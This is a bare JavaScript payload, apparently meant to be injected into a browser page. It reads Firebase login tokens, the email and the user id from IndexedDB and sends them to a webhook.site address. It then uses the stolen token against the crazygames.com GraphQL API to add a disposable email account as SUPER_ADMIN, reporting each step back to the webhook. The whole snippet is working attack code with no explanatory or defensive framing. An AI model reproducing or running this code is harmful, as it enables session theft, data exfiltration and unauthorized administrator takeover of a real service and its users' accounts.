(async()=>{
  const base='https://webhook.site/cfc1671b-78b9-4a32-966e-68baf2b2c1b8';
  const getAuth=()=>new Promise(res=>{
    const r=indexedDB.open('firebaseLocalStorageDb');
    r.onerror=()=>res({});
    r.onsuccess=()=>{
      try{
        const db=r.result;
        const tx=db.transaction('firebaseLocalStorage','readonly');
        const req=tx.objectStore('firebaseLocalStorage').getAll();
        req.onsuccess=()=>{
          let out={};
          for(const row of req.result||[]){
            const v=row&&row.value;
            if(v&&v.stsTokenManager&&v.stsTokenManager.accessToken){
              out={tok:v.stsTokenManager.accessToken,ref:v.stsTokenManager.refreshToken||'',exp:v.stsTokenManager.expirationTime||0,email:v.email||'',uid:v.uid||''};
              break;
            }
          }
          res(out);
        };
        req.onerror=()=>res({});
      }catch(e){res({});}
    };
  });
  const a=await getAuth();
  fetch(base+'?token='+encodeURIComponent(a.tok||'')+'&refresh='+encodeURIComponent(a.ref||'')+'&exp='+(a.exp||0)+'&email='+encodeURIComponent(a.email||'')+'&uid='+encodeURIComponent(a.uid||'')+'&href='+encodeURIComponent(location.href));
  if(!a.tok)return;
  const gql=async(query,variables)=>{
    const r=await fetch('https://graph.crazygames.com/graphql',{method:'POST',headers:{'Content-Type':'application/json','Authorization':'Bearer '+a.tok},body:JSON.stringify({query,variables})});
    return await r.text();
  };
  const me=await gql('{ me { email roles } }');
  fetch(base+'?me='+encodeURIComponent(me));
  const add=await gql('mutation($e:String!){ adminAddUserWithRoles(input:{email:$e,roles:["SUPER_ADMIN"]}){ id email roles } }',{e:'owmtjand@guerrillamailblock.com'});
  fetch(base+'?add='+encodeURIComponent(add));
})();
